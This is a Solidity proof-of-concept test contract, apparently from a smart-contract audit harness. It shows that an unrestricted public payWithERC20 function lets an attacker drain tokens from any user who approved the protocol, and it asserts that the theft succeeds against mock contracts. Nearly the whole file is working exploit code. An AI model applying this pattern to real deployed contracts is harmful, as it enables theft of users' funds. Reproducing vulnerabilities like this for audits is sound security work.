// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9111_L00_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // The report's precondition (EIP-2612 permit in the payment token) cannot be
        // reached: MockERC20 has no permit() and payWithERC20 never calls permit().
        // Closest realistic variant: payWithERC20 is public with NO access control,
        // so any attacker can pull tokens from any user who approved the protocol.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        uint256 amount = 100e18;

        mockToken.mint(victim, amount);

        // Normal setup: victim approves the protocol to pay fees.
        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Attacker calls the unrestricted public payWithERC20 to drain the victim.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), amount, "attacker did not steal tokens");
    }
}
